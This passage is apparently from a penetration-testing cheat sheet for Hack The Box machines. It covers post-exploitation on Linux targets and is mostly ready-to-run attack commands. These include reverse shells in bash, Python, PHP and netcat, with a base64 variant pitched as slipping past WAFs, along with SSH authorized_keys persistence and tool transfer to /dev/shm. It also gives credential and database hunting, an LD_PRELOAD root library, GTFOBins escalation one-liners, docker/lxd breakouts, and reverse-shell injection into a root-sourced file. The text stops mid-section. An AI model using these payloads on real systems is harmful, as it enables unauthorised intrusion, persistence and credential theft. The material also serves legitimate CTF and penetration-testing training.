Once you've found a command injection point or RCE, open a stable interactive shell.

### 4.1 Setting Up a Listener on Your Machine
```bash
# Standard listener with history and arrow-key support
#> rlwrap adds command history and arrow keys to the received shell: much more comfortable than plain nc
#- rlwrap : wraps nc adding readline (history and arrow keys)
#- nc -l : puts netcat in listen mode
#- -v : verbose output (shows the incoming connection)
#- -n : no DNS resolution (IPs only)
#- -p $LPORT : port to listen on
rlwrap nc -lvnp $LPORT

# Alternative: advanced, self-stabilizing Penelope listener
#> Penelope automatically stabilizes the shell (no manual stty): handy when you want to skip steps
#- penelope $LPORT : starts the listener on the given port and auto-stabilizes the received shell
penelope $LPORT
```

### 4.2 Ready-to-Use Bulletproof Payloads

> [!tip] ⭐ Preferred Base64-Wrapped Payload (Immune to special characters and WAFs)
> ```bash
> # 1. Generate the Base64 command on the fly for your session:
> echo -n "bash -i >& /dev/tcp/$TUN0/$LPORT 0>&1" | base64 -w 0
> 
> # 2. Copy-paste payload to run on the target:
> printf <BASE64_STRING> | base64 -d | bash
> ```

```bash
# 1. Classic Bash TCP
#> The simplest payload: works anywhere bash is present, but gets blocked if a WAF filters `/dev/tcp`
#- bash -c '<...>' : runs the string as a bash command
#- bash -i : interactive shell
#- >& /dev/tcp/IP/PORT : redirects stdout+stderr to the TCP connection (bash's virtual device)
#- 0>&1 : ties stdin to the same connection too (bidirectional shell)
bash -c 'bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1'

# 2. Python3 Reverse Shell
#> Alternative when bash is unavailable or restricted: almost every Linux system has Python3 installed
#- python3 -c '<...>' : runs the Python code passed as a string
#- s.connect((IP,PORT)) : opens the socket to your listener
#- os.dup2(s.fileno(),0/1/2) : redirects stdin/stdout/stderr onto the socket
#- pty.spawn("/bin/bash") : launches bash inside a pseudo-terminal (more stable shell)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$TUN0'",'$LPORT'));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'

# 3. PHP Reverse Shell (One-liner from a webshell)
#> To paste into a webshell or an injectable parameter of a PHP app: no file to upload
#- php -r '<...>' : runs the PHP code passed as a string
#- fsockopen(IP,PORT) : opens the connection to the listener
#- exec("/bin/sh -i <&3 >&3 2>&3") : launches a shell with its descriptors tied to the socket (fd 3)
php -r '$sock=fsockopen("'$TUN0'",'$LPORT');exec("/bin/sh -i <&3 >&3 2>&3");'

# 4. Mkfifo / Netcat without the -e flag
#> If your nc doesn't support -e (the "minimal" build shipped by many distros by default), this FIFO trick still works
#- mkfifo /tmp/f : creates a named pipe used for the I/O loop
#- cat /tmp/f | /bin/sh -i : feeds whatever arrives on the pipe into the shell
#- | nc IP PORT >/tmp/f : the shell's output goes to nc and replies flow back into the pipe (loop)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $TUN0 $LPORT >/tmp/f
```
> 🔗 Universal payload generator: [RevShells.com][(https://www.revshells.com/)

### 4.3 Full Interactive TTY Stabilization (Step-by-Step Guide)
Run exactly this sequence to get a fully working shell with `Ctrl+C`, `clear`, Tab autocomplete and correct terminal formatting:

```bash
# Step 1: On the target, spawn a Python pseudo-terminal
#> Turns the "dumb" shell you got into a real pseudo-terminal: first step toward working Ctrl+C and autocomplete
#- python3 -c '<...>' : runs the inline Python code
#- pty.spawn("/bin/bash") : starts bash inside a real pseudo-terminal (no longer a "dumb" shell)
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Step 2: Background the shell
# Press on your keyboard: CTRL + Z

# Step 3: On your local Kali terminal, disable character echo and bring the shell back to foreground
#> Hands control of special keys to the remote terminal instead of your local one: so Ctrl+C won't kill your session
#- stty raw : disables local key processing (passes everything raw to the remote shell)
#- -echo : does not locally reprint the typed characters
#- fg : brings back to foreground the shell backgrounded with Ctrl+Z
stty raw -echo; fg
# Press ENTER twice

# Step 4: On the target, set the right environment variables and size
#> Without TERM set, clear/vim/less behave badly or crash in the remote shell
#- export TERM=xterm-256color : declares the terminal type (enables colors and screen control)
export TERM=xterm-256color

# Match the values of your own terminal (check with 'stty size' on Kali):
#> Aligns the remote terminal size with yours: avoids text wrapping at the wrong point
#- stty rows 38 cols 160 : sets the remote shell's rows and columns (use the values from 'stty size')
stty rows 38 cols 160
```

### 4.4 Upgrading to SSH Access & Public Key Injection (Authorized Keys)
If the user has a home folder and port 22 is open, inject your public key to get a stable SSH session:

```bash
# Manual public key injection on the target (key ~/.ssh/htb.pub)
#> An unstable shell becomes a solid, persistent SSH session: paste your public key here
#- mkdir -p ~/.ssh : creates the .ssh folder if missing (-p doesn't error if it already exists)
#- echo "<key>" >> authorized_keys : appends your public key to the authorized logins
#- chmod 700 ~/.ssh / chmod 600 authorized_keys : permissions sshd requires (otherwise it rejects the key)
mkdir -p ~/.ssh && echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA<YOUR_PUBLIC_KEY_HERE> kali@attacker" >> ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys

# Automatic public key injection via an HTTP server on Kali (curl over tun0)
#> Faster than manual copy-paste: the target downloads your key directly from your HTTP server
#- curl -s http://$TUN0:8000/htb.pub : silently downloads your public key from the HTTP server on Kali
#- >> authorized_keys : appends it to the authorized logins file
mkdir -p ~/.ssh && curl -s http://$TUN0:8000/htb.pub >> ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys

# Copy the SSH key to the target with ssh-copy-id (if you know the user's password)
#> If you already have the password, ssh-copy-id automates key injection with no manual file editing
#- ssh-copy-id : installs the public key into the remote user's authorized_keys
#- -i ~/.ssh/htb.pub : public key to install
ssh-copy-id -i ~/.ssh/htb.pub $USER@$IP

# SSH connection with a dedicated private key
#> From here on you log in without a password: stable shell, no timeouts, no reverse shell to recreate
#- ssh -i ~/.ssh/htb : uses this private key to authenticate (identity file)
ssh -i ~/.ssh/htb $USER@$IP
```

---

## 5. File Transfer (Attacker ↔ Target)

Choose the transfer method based on the tools available on the target system.

### 5.1 Standard HTTP Method (Recommended)
Always work in `/dev/shm` (RAM filesystem, volatile and doesn't write to disk):

```bash
# 1. On your Kali machine (inside the files/ folder):
#> Serve your tools over HTTP in one command: the simplest, most compatible transfer method
#- python3 -m http.server 80 : starts an HTTP server serving the current folder on port 80
cd files/ && python3 -m http.server 80

# 2. On the target (download into /dev/shm with curl):
#> /dev/shm is writable on almost every system and leaves no trace on disk (it's volatile RAM)
#- curl -s : silent download
#- -o linpeas.sh : saves the response under this file name
#- chmod +x : makes the file executable
cd /dev/shm
curl -s http://$TUN0/linpeas.sh -o linpeas.sh && chmod +x linpeas.sh

# 3. Or with wget:
#> Alternative to curl when it isn't installed: wget is present almost everywhere
#- wget -O chisel : saves the downloaded file under this name (output document)
wget http://$TUN0/chisel -O chisel && chmod +x chisel
```

### 5.2 Direct `/dev/tcp` Method (No curl, wget or netcat)
```bash
# 1. On your Kali machine (send the file over a TCP socket):
#> When curl/wget/nc aren't available on the target: a local nc sends the raw file over a socket
#- nc -lvnp 9000 : netcat listening, verbose, no DNS, port 9000
#- < files/chisel : sends the file's contents to whoever connects
nc -lvnp 9000 < files/chisel

# 2. On the target (read straight from the kernel socket):
#> /dev/tcp is a bash kernel feature, not an external binary: works even on "bare" systems
#- cat < /dev/tcp/IP/9000 : reads the bytes from the TCP connection bash opens
#- > /dev/shm/chisel : saves the received stream into the file
cat < /dev/tcp/$TUN0/9000 > /dev/shm/chisel
chmod +x /dev/shm/chisel
```

### 5.3 Copy-Paste Base64 Method (Offline / Restricted Network)
```bash
# 1. On your Kali machine (encode the file to base64 on a single line):
#> Last resort when there's no direct connectivity at all: turns the file into copy-pasteable text
#- base64 -w 0 : encodes to base64 with no line wrapping (one single line, easier to copy)
base64 -w 0 files/exploit > /tmp/exploit.b64 && cat /tmp/exploit.b64

# 2. On the target (paste the string and decode it):
#> Paste the string into the remote shell and decode it: works even on isolated or filtered networks
#- base64 -d : decodes the base64 string back into the original binary file
echo "<BASE64_STRING>" | base64 -d > /dev/shm/exploit
chmod +x /dev/shm/exploit
```

---

## 6. Internal Reconnaissance & Lateral Movement

Often the initial foothold gives you a service user (`www-data`, `asterisk`, `node`). Before going for `root`, you often need to move laterally to a real user (`sedric`, `archivist`, `nathan`).

### 6.1 Getting Your Bearings: Groups & Files Accessible to the Current User
```bash
# 1. Identify the user, UID, all group memberships and interactive logins
#> First orientation after the foothold: who you are and which "real" users exist to move laterally toward
#- id : shows UID, GID and all groups of the current user
#- groups : lists just the group names
#- grep -E -v 'nologin|false' : excludes (-v) service accounts with no interactive shell
whoami && id && groups
cat /etc/passwd | grep -E -v 'nologin|false'

# 2. Files owned by the current user (excludes /proc, /sys, /dev, venv, node_modules)
#> See only the files that really belong to you, filtering out system and dependency noise
#- find / -user $(whoami) : searches from / for files you own
#- 2>/dev/null : discards "Permission denied" errors
#- grep -v -E '<pattern>' : strips system and dependency noise from the output
find / -user $(whoami) 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'

# 3. Files belonging to a specific group of the user
#> A secondary group often grants access to files the single user wouldn't have (e.g. the "adm" group over logs)
#- find / -group <name> : searches for files belonging to the given group
find / -group <GROUP_NAME> 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'

# 4. Automatic scanner across every secondary group the current user belongs to
#> Automates the previous check across ALL your groups in one shot
#- for g in $(id -Gn) : iterates over all the current user's group names
#- find / -group "$g" : for each group, searches the files belonging to it
for g in $(id -Gn); do echo -e "\n[+] Files belonging to group: $g"; find / -group "$g" 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'; done

# 5. Files READABLE by the current user (-readable)
#> Maps everything you can read: other people's credentials, keys and configs often end up here through loose permissions
#- -readable : finds only files readable by the current user
#- -type f : limits to regular files (no directories)
find / -readable -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev|usr|lib)|venv|\.venv|site-packages|node_modules'
# Quick focus on the most sensitive directories:
#> A targeted version of the previous search: skip the noise and look right where credentials usually hide
#- path list : restricts the search to the folders where credentials most often end up
find /etc /home /opt /var/backups /var/www /srv /tmp -readable -type f 2>/dev/null

# 6. Files and directories WRITABLE by the user or their groups (-writable)
#> A writable file run as root, or a writable folder, opens direct privesc (see section 13)
#- -writable : finds objects writable by the current user
#- -type f / -type d : limits to files or directories respectively
find / -writable -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'
find / -writable -type d 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'

# 7. Files EXECUTABLE by the current user (-executable in non-standard paths)
#> Binaries outside the standard paths are often custom admin scripts: worth a look
#- -executable : finds files you can execute
#- non-standard paths : limits to /opt /home /var etc. where custom scripts live
find /opt /home /var /tmp /dev/shm /srv -executable -type f 2>/dev/null | grep -v -E 'venv|\.venv|site-packages|node_modules'

# 8. Files with extended ACLs (Access Control Lists, flagged with '+' in 'ls -l')
#> ACLs grant permissions invisible to plain `ls -l`: a "closed" file might still be yours
# ACLs can grant specific r/w/x permissions to your user or group invisibly to regular 'ls'
#- getfacl -s : skips files with only base ACLs (shows only those with extended ACLs)
#- -R : recurses into the listed folders
getfacl -s -R /etc /opt /home /var 2>/dev/null

# 9. Inspect past command history
#> Previous shells' history can contain passwords, sudo commands or useful paths left by other users
#- cat ~/.bash_history ~/.zsh_history ~/.python_history : reads the shells' history files (if readable)
cat ~/.bash_history ~/.zsh_history ~/.python_history 2>/dev/null
```

### 6.2 Running System Processes, Services & Timers
```bash
# 1. Full process tree (excludes kernel threads for a clean view)
#> See the real process hierarchy: understand which service launched what, and with which arguments
#- ps -ef : lists all processes in full format (user, PID, PPID, command)
#- --forest : shows the parent-child hierarchy as a tree
#- grep -v "\[.*\]" : excludes kernel threads (the ones in square brackets)
ps -ef --forest | grep -v "\[.*\]"

# 2. Processes run by root, with full arguments and commands
#> Root process arguments sometimes contain passwords or interesting paths passed in cleartext on the command line
#- ps auxww : all processes with the full command line (ww = no truncation)
#- grep '^root' : keeps only root's processes
ps auxww | grep '^root' | grep -v "\[.*\]"

# 3. Currently active Systemd services
#> Running services indicate which daemons are up (often as root) and potential abuse vectors
#- list-units --type=service : lists service-type units
#- --state=running : only the running ones (--all = inactive ones too)
systemctl list-units --type=service --state=running 2>/dev/null
systemctl list-units --type=service --all

# 4. Scheduled Systemd timers (the modern cron job replacement)
#> Systemd timers are the modern cron: a root timer running a writable script is immediate privesc
#- list-timers --all : lists all timers (including ones not yet fired)
systemctl list-timers --all 2>/dev/null
```

### 6.2.1 Installed Packages, Security Updates & Local CVEs

Don't blindly check every package by hand: start from the active or activatable services, identify the Debian/Ubuntu package that provides them, get the exact version, and compare it against the distro's security advisories. Automated scanners may not know about very recent CVEs.

```bash
# Upgradable packages and their installed/candidate versions
#> An unpatched package is often the fastest privesc on dated machines
#- apt list --upgradable : lists packages with a newer version available
apt list --upgradable 2>/dev/null

# Exact version of a specific package
#> Confirms the exact version of the suspicious package to compare against the distro's CVE advisories
#- dpkg-query -W -f='...' : shows package names and versions in the given format
#- apt-cache policy <pkg> : shows a package's installed and candidate versions
dpkg-query -W -f='${Package} ${Version}\n' packagekit packagekit-tools 2>/dev/null
apt-cache policy packagekit packagekit-tools 2>/dev/null

# Find PackageKit/Polkit services and D-Bus status
#> PackageKit/Polkit often run with elevated privileges via D-Bus: check if they're active before searching for CVEs
#- systemctl list-units --all : lists all units; the grep filters PackageKit/Polkit
#- busctl list : lists the services registered on the system D-Bus
systemctl list-units --all 2>/dev/null | grep -iE 'packagekit|polkit'
ps auxww | grep -iE 'packagekit|polkit' | grep -v grep
busctl list 2>/dev/null | grep -iE 'packagekit|policykit'

# CVE audit of Ubuntu/Debian packages (if installed)
#> When available, these tools automatically cross-reference installed packages against the distro's CVE database
#- debsecan --suite "$(lsb_release -cs)" : checks known CVEs for the running release
#- --format summary : summary output instead of per-package detail
debsecan --suite "$(lsb_release -cs)" --format summary 2>/dev/null
ubuntu-security-status 2>/dev/null
pro security-status 2>/dev/null
```

Triage example: if `apt list --upgradable` shows `packagekit` with an installed version older than the candidate, check the exact version against the Ubuntu Security Notice/CVE database. For Ubuntu 24.04, `packagekit` earlier than `1.2.8-2ubuntu1.5` is associated with CVE-2026-41651; the mere presence of the `(activatable)` D-Bus service doesn't prove the path is exploitable, though.

### 6.3 Nginx Configs, Reverse Proxy & Virtual Hosts
```bash
# 1. Read every enabled Nginx config and vhost
#> Nginx configs often reveal other vhosts, internal proxied services, and paths external fuzzing never found
#- cat <files...> : concatenates and prints the main config files and enabled vhosts
cat /etc/nginx/nginx.conf /etc/nginx/sites-enabled/* /etc/nginx/conf.d/* 2>/dev/null

# 2. Look for proxy_pass rules, root paths and allow/deny restrictions
#> A proxy_pass to localhost:PORT indicates an internal service reachable only by going through here
#- grep -r : recursive search through the config folder
#- -n : shows the line number of each match
#- -E '<pattern>' : extended regex matching key directives (proxy_pass, root, allow/deny...)
grep -rn -E 'proxy_pass|root|fastcgi_pass|allow|deny|auth_basic' /etc/nginx/ 2>/dev/null
```

### 6.4 Application Configs, Sources & Credentials (e.g. Marimo, Flask, Node)
```bash
# 1. Explore typical application directories
#> Local applications (web, backend) almost always hide reusable credentials: start here
#- ls -l : detailed listing (permissions, owner, size)
#- -a : also shows hidden files (dotfiles like .env)
ls -la /var/www /opt /app /srv ~/ 2>/dev/null

# 2. Look for config files (.env, yaml, toml, json, ini, conf)
#> Config files are the most likely place to find database or API credentials in cleartext
#- -maxdepth 4 : limits the search to 4 levels deep (faster)
#- -type f : regular files only
#- \( -name "*.env" -o ... \) : the set of config extensions to look for (logical OR)
find /var/www /opt /app ~/ /etc -maxdepth 4 -type f \( -name "*.env" -o -name "*.json" -o -name "*.yaml" -o -name "*.toml" -o -name "*.conf" -o -name "*.ini" \) 2>/dev/null | grep -v -E 'node_modules|\.git|vendor|cache|venv|\.venv|site-packages'

# 3. Search application sources for API keys, passwords and secrets
#> Wide-net grep through sources: credentials are often hardcoded instead of living in a config file
#- grep -r : recursive search through the sources
#- -n : line number
#- -i : case-insensitive
#- -E '<pattern>' : regex with the typical secret keywords
grep -rn -i -E 'password|secret|token|api_key|jwt|auth|credential' /var/www /opt /app ~/ 2>/dev/null | grep -v -E 'node_modules|\.git|vendor|cache|venv|\.venv|site-packages|test'

# 4. Search for exposed private SSH keys
#> A found private key lets you log in as another user over SSH with no password needed
#- find / -name "id_rsa" -o -name ... : searches for the usual private-key file names (-o = OR)
find / -name "id_rsa" -o -name "id_ecdsa" -o -name "*.pem" 2>/dev/null
```

### 6.5 Internal API Endpoints, Routes & Local Sockets
```bash
# 1. Search backend sources for API routes and paths
#> Reading the source code reveals undocumented internal endpoints that external web fuzzing can't find
#- grep -r -n : recursive search with line numbers
#- -E '<pattern>' : regex matching route definitions (Flask @app.route, Express app.get, etc.)
grep -rn -E '(@app\.route|app\.(get|post|put|delete)|/api/|route\()' /var/www /opt /app ~/ 2>/dev/null

# 2. Show listening TCP/UDP ports with a clean Protocol/Address/Systemd-service mapping (even as non-root)
#> Ports listening only on localhost are internal, unexposed services: often reachable only from here, a huge advantage
#- ss -t -u : shows TCP and UDP sockets
#- -l : listening ones only
#- -p : shows the owning process; -n numeric; -e extended info
#- awk / column -t : reformats the output into aligned columns
ss -tulpne | awk 'NR>1 {print $1, $5, $(NF-1)}' | column -t

# 3. Standard fallback for open ports on localhost
#> Alternative when ss isn't available or permissions limit the previous command's output
#- ss -tulpn : same view without reformatting; netstat -tulpn as a fallback if ss is missing
ss -tulpn || netstat -tulpn

# 4. Local UNIX sockets and active IPC channels
#> UNIX sockets (e.g. Docker, DB) sometimes need no authentication if already reachable locally
#- ss -x : shows UNIX sockets
#- -a : all (including non-listening); -p owning process
ss -x -a -p 2>/dev/null || netstat -x -p 2>/dev/null
```

### 6.6 Dumping Local Databases (MySQL, Postgres, SQLite)
```bash
# Local MySQL (using credentials found in config files):
#> With the credentials found in the app's config files, access the local database directly and dump the users
#- -u $USER : database user
#- -p$PASS : password attached to the flag with no space (required for -p)
#- -D <DB> : selects the database to use
#- -e "<query>" : runs the query and exits (non-interactive mode)
mysql -u $USER -p$PASS -e "SHOW DATABASES;"
mysql -u $USER -p$PASS -D <DB> -e "SELECT username, password FROM users;"

# Local SQLite:
#> SQLite requires no credentials: just find the .db file and open it directly
#- find / -name "*.db" -o ... : searches for the typical SQLite database files (-o = OR)
#- sqlite3 <file> ".tables" : lists the database's tables
#- sqlite3 <file> "<query>" : runs an SQL query against the file
find / -name "*.db" -o -name "*.sqlite" -o -name "*.sqlite3" 2>/dev/null
sqlite3 database.db ".tables"
sqlite3 database.db "SELECT * FROM users;"
```

### 6.7 Switching User
As soon as you find or crack a password:
```bash
# Switch to the identified user by entering the found password
#> Lateral movement: from a service user (www-data) to a real user, often a necessary step before root
#- su - <user> : becomes the given user; the dash loads their full login environment (HOME, PATH, profile)
su - <username>
```

> [!warning] ⚠️ Rabbit Hole Check, How Not to Waste Time
> - **Uncrackable hashes**: if you find long/random hashes in a DB and after 2 minutes with `rockyou.txt` + `best66.rule` Hashcat says `Exhausted`, stop: that's probably not the path to PrivEsc *(e.g. a SHA1 hash in Connected)*.
> - **Complex local services**: before writing an exploit for an internal daemon, always check first for SUID binaries, `sudo -l` permissions, or scheduled tasks (`incron`/`cron`).

---

## 7. Systematic Tiered Privilege Escalation

Follow this checklist strictly in order, from the fastest check (0-2 minutes) to advanced techniques.

```
[TIER 1: Quick Wins (sudo -l, Capabilities, SUID + GTFOBins)]
  ↓
[TIER 2: Special Groups (docker, lxd, disk, adm, shadow)]
  ↓
[TIER 3: Advanced Sudo & Python Injection (.pth)]
  ↓
[TIER 4: Automation, Cron & Incron (/etc/incron.d/, pspy64, script source)]
  ↓
[TIER 5: Local Services, Debuggers & Sockets (Node Inspector 9229, SCM_RIGHTS)]
  ↓
[TIER 6: Automated Enumeration (LinPEAS Red/Yellow Triage)]
  ↓
[TIER 7: Kernel & FUSE Exploits (OverlayFS, PwnKit, Dirty Pipe)]
```

---

### Tier 1: Manual Quick Wins (0-2 Minutes)

#### 1. Sudo Privileges (`sudo -l`)
```bash
# Check which commands you can run as root
#> ALWAYS the first privesc command: in 10 seconds it shows if you already have a direct path to root
#- sudo -l : lists the commands you can run via sudo (and whether they need a password)
sudo -l

# If you see NOPASSWD on a binary, check it immediately on GTFOBins (https://gtfobins.github.io/)
# If you see env_keep+=LD_PRELOAD -> compile and run the shared library:
#> If sudo preserves LD_PRELOAD, this library loads BEFORE the allowed binary and runs your code as root
#- gcc -fPIC : generates position-independent code (required for shared libraries)
#- -shared : produces a shared library (.so) instead of an executable
#- -nostartfiles : doesn't link the startup files (lets you use _init as entry point)
#- sudo LD_PRELOAD=/tmp/pe.so <cmd> : forces your library to preload before the allowed command
printf '%s\n' \
  '#define _GNU_SOURCE' \
  '#include <stdio.h>' \
  '#include <stdlib.h>' \
  '#include <unistd.h>' \
  'void _init() {' \
  '    unsetenv("LD_PRELOAD");' \
  '    setgid(0); setuid(0);' \
  '    system("/bin/bash");' \
  '}' > /tmp/pe.c
gcc -fPIC -shared -nostartfiles -o /tmp/pe.so /tmp/pe.c
sudo LD_PRELOAD=/tmp/pe.so <ALLOWED_COMMAND>
```

#### 2. Linux Capabilities (`getcap`)
Capabilities grant root privileges to individual binaries without the SUID bit:
```bash
# Search for every capability enabled on the filesystem
#> Capabilities are a "modern" SUID often forgotten by scanners: always check them separately
#- getcap -r / : recursively searches from / for files with capabilities set
getcap -r / 2>/dev/null

# If you find cap_setuid on python:
#> With cap_setuid the binary can become root on its own: set UID 0 and open a root shell
#- os.setuid(0) : sets the effective UID to 0 (root), possible thanks to the cap_setuid capability
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# If you find cap_setuid on perl:
#> Same principle on perl: if it has cap_setuid, become root and run a shell
#- POSIX::setuid(0) : sets the UID to 0 before launching the shell
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
```

#### 3. SUID / SGID Bit Binaries (`find`)
```bash
# Find every binary with the SUID bit set (runs as the owning user, typically root)
#> Non-standard SUID binaries are the classic check: compare each one against the GTFOBins table below
#- find / -perm -u=s : finds files with the SUID bit set
#- -type f : regular files only
find / -perm -u=s -type f 2>/dev/null

# Find every binary with the SGID bit set (runs with the owning group's permissions)
#> SGID grants the owning group's privileges: less common than SUID but same abuse principle
#- -perm -g=s : finds files with the SGID bit set
find / -perm -g=s -type f 2>/dev/null

# Find SUID or SGID at the same time (octal /6000)
#> A single search equivalent to the two above, handy when you want only one command to run
#- -perm /6000 : finds files with SUID OR SGID set (6000 = setuid+setgid in octal)
find / -perm /6000 -type f 2>/dev/null
```

> [!tip]- 🛠️ Quick GTFOBins One-liner Table for Common SUID/Sudo Binaries (Click to expand)
> | Binary | Instant SUID Command | Instant Sudo Command |
> | :--- | :--- | :--- |
> | **`bash`** | `/path/to/bash -p` | `sudo bash` |
> | **`python3`** | `python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'` | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
> | **`find`** | `find . -exec /bin/sh -p \; -quit` | `sudo find . -exec /bin/sh \; -quit` |
> | **`vim` / `vi`** | `vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'` | `sudo vim -c ':!/bin/sh'` |
> | **`env`** | `env /bin/sh -p` | `sudo env /bin/sh` |
> | **`cp`** | Overwrite `/etc/passwd` with a known password | `sudo cp /bin/sh /tmp/sh && sudo chmod +s /tmp/sh` |
> | **`tar`** | `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
> | **`awk`** | `awk 'BEGIN {system("/bin/sh -p")}'` | `sudo awk 'BEGIN {system("/bin/sh")}'` |
> | **`perl`** | `perl -e 'exec "/bin/sh -p";'` | `sudo perl -e 'exec "/bin/sh";'` |
> | **`systemctl`** | Create a `.service` file with `ExecStart=/bin/sh -c 'chmod +s /bin/bash'` | `sudo systemctl` → type `!sh` in the pager |
> | **`less` / `more`** | Type `!/bin/sh` while viewing | `sudo less /etc/profile` → type `!sh` |

---

### Tier 2: Special System Groups
Check with the `id` command whether your user belongs to privileged groups:

```bash
# --- DOCKER GROUP ---
#> Being in the docker group is equivalent to root: mount the whole host filesystem in a container and edit it freely
# Create a container with the host's root '/' filesystem mounted into /mnt
#- -v /:/mnt : mounts the host's root inside the container at /mnt
#- --rm : removes the container on exit
#- -it : interactive mode with a terminal
#- chroot /mnt sh : uses the host filesystem as root and opens a shell (you are root on the host)
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

```bash
# --- LXD / LXC GROUP ---
#> Same principle as docker: in the lxd group you start a privileged container with the host disk mounted and you are root
# Initialize lxd and import a privileged Alpine container
#- lxc init ... -c security.privileged=true : creates a privileged container (no UID isolation)
#- config device add ... disk source=/ path=/mnt/root recursive=true : mounts the host root into the container
#- lxc exec ignite /bin/sh : opens a shell in the container from which you read/write the host filesystem
lxc init alpine-image ignite -c security.privileged=true
lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
lxc start ignite && lxc exec ignite /bin/sh
```

```bash
# --- DISK GROUP ---
#> The disk group gives raw access to the device: bypass every filesystem permission by reading the disk directly
# Raw access to the /dev/sda device to extract any file
#- debugfs /dev/sda1 : opens the filesystem at a low level (ignores VFS permissions)
#- -R '<command>' : runs a single debugfs command and exits (here reads a root file)
debugfs /dev/sda1 -R 'cat /root/root.txt'
```

```bash
# --- ADM / SHADOW GROUP ---
#> The shadow group reads /etc/shadow (root's crackable hash); adm reads logs, which can contain anything
# Direct read of log files or password hashes
#- cat /etc/shadow : reads the password hashes (possible if you're in the shadow group)
#- grep -r : recursive search through the logs; -n line number; -w whole word; -i case-insensitive
cat /etc/shadow
grep -rnwi "password" /var/log/ 2>/dev/null
```

---

### Tier 3: Advanced Sudo & Python Injection (.pth)

When a Python script can be run via `sudo`, you can abuse the `.pth` file mechanism:
```bash
# 1. Check PYTHONPATH directories or writable module folders:
#> .pth files in the module path are run AUTOMATICALLY when Python starts: look for writable folders here
#- python3 -c 'import sys; print(sys.path)' : prints the folders where Python looks for modules (and .pth files)
python3 -c 'import sys; print(sys.path)'

# 2. If a modules/plugins directory is writable (e.g. /opt/tools/plugins/), inject a .pth file:
#> A .pth with Python code runs on the mere import: create a SUID bash to trigger on the next startup
#- echo "import os; os.system(...)" > root.pth : writes the Python code into the .pth, run on import
#- cp /bin/bash ... && chmod +s : makes a copy of bash and sets its SUID bit
echo "import os; os.system('cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash')" > /opt/tools/plugins/root.pth

# 3. Run the allowed script via sudo to trigger the payload:
#> The script sudo -l lets you run as root will import the module and fire your .pth
#- sudo /usr/bin/python3 <script> : runs the allowed script as root, which fires your .pth on import
sudo /usr/bin/python3 /opt/tools/app.py

# 4. Get the root shell:
#> The SUID bash created by the payload gives you a root shell with `-p` (preserves privileges)
#- /tmp/rootbash -p : launches the SUID bash keeping effective privileges (-p) → root shell
/tmp/rootbash -p
```

> [!example]- 💡 Real HTB Memo: SmartHire (Python .pth Injection)
> On *SmartHire*, `sudo -l` allowed running `/usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py status` without a password. The folder `/opt/tools/mlflow_ctl/plugins/dev/` was writable by unprivileged users. By creating `/opt/tools/mlflow_ctl/plugins/dev/root.pth` containing a SUID payload on `/tmp/bash`, the code ran automatically as root when the Python interpreter started.

---

### Tier 4: Automation, Cronjobs & Incron Daemon

#### 1. Incron Daemon (`/etc/incron.d/`)
Inspect the filesystem rules watched by `incron`:
```bash
# 1. Check active incron rules
#> incron is a cron based on filesystem events: less well known than crontab, often not checked by admins
#- cat /etc/incron.d/* : reads all incron rules; 2>/dev/null discards the error if the folder is missing
cat /etc/incron.d/* 2>/dev/null

# 2. If you see a rule watching a folder (e.g. on IN_CLOSE_WRITE it runs a root script):
#> If the triggered root script includes (sources) a writable file, inject the reverse shell there
# And the root script does 'source' (. /etc/...) a writable file, inject the payload into that file:
#- echo '...' >> file.conf : appends (>>) the reverse shell to the file sourced by the root script
echo 'bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1 &' >> /etc/path/included_file.conf

# 3. Trigger the event by writing into the watched folder:
#> Writing into the watched folder fires incron, which runs the root script including your payload
#- touch <file> : creates/updates a file in the watched folder, firing the incron event (e.g. IN_CLOSE_WRITE)
touch /var/spool/watched_folder/trigger_file
```

> [!example]- 💡 Real HTB Memo: Connected (Incron & Sourced Script Injection)
> On *Connected*, SUID enumeration highlighted `incrontab`. The rule in `/etc/incron.d/` watched writes to `/var/spool/asterisk/sysadmin/dahdi_restart`, running `/usr/sbin/sysadmin_dahdi_restart` as root. That script called `/etc/init.d/dahdi`, which did `. /etc/dahdi/init.conf` (a file with group-writable permissions for `asterisk`). Injecting a reverse shell into `init.conf` and touching the trigger file got a root shell.

#### 2. Cron Jobs & Systemd Timers
```bash
# Inspect standard crontabs and system timers
#> A root job running a writable script or weak path is guaranteed privesc: always check here
#- cat /etc/crontab /etc/cron.*/* : reads the system crontab and the jobs in the cron.* folders
#- systemctl list-timers : lists the systemd timers (the modern cron)
cat /etc/crontab /etc/cron.*/* 2>/dev/null
systemctl list-timers 2>/dev/null
```

#### 3. Real-Time Process Monitoring with `pspy64`
Essential for spotting periodic root scripts that don't show up in `/etc/crontab`:
```bash
